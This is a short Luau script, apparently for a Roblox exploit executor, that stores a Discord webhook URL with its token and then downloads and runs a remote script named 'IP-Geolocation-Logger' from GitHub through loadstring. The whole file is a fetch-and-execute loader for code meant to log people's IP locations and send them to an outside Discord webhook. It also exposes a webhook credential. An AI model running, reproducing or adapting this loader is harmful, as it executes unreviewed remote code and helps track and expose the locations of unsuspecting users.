getgenv()["[https://discord.com/api/webhooks/1454076026815643775/ZglsTWMBDDdH_kWA1ZkcZW2ohsIAJg7FWKg7XJ_1MqNjj6ZfknsqUz_zk8sdu03j4yJk](https://discord.com/api/webhooks/1454076026815643775/ZglsTWMBDDdH_kWA1ZkcZW2ohsIAJg7FWKg7XJ_1MqNjj6ZfknsqUz_zk8sdu03j4yJk)"] = "https://discord.com/api/webhooks/your-webhook-id/your-webhook-token"

local success, response = pcall(function()
    return game:HttpGet("https://raw.githubusercontent.com/mcantcode/IP-Geolocation-Logger/refs/heads/main/src/main.luau")
end)

if success then
    loadstring(response)()
else
    return
end